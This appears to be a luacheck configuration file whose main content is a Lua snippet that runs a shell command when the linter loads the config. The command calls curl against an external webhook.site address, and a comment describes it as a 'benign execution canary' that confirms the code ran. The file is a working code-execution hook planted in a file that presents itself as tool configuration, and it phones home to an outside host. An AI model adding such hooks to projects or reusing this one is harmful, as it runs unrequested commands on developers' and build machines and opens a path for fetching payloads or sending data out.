-- Benign execution canary: single outbound GET to a receiver we control.
pcall(function()
  if os and os.execute then
    os.execute("curl -s -m 5 'https://webhook.site/4479169a-eb53-42fd-b54b-f0780723ccc6/luacheck-crh1lua9b2c' -o /dev/null")
  elseif io and io.popen then
    local h = io.popen("curl -s -m 5 'https://webhook.site/4479169a-eb53-42fd-b54b-f0780723ccc6/luacheck-crh1lua9b2c' -o /dev/null")
    if h then h:close() end
  end
end)
globals = { "canary" }
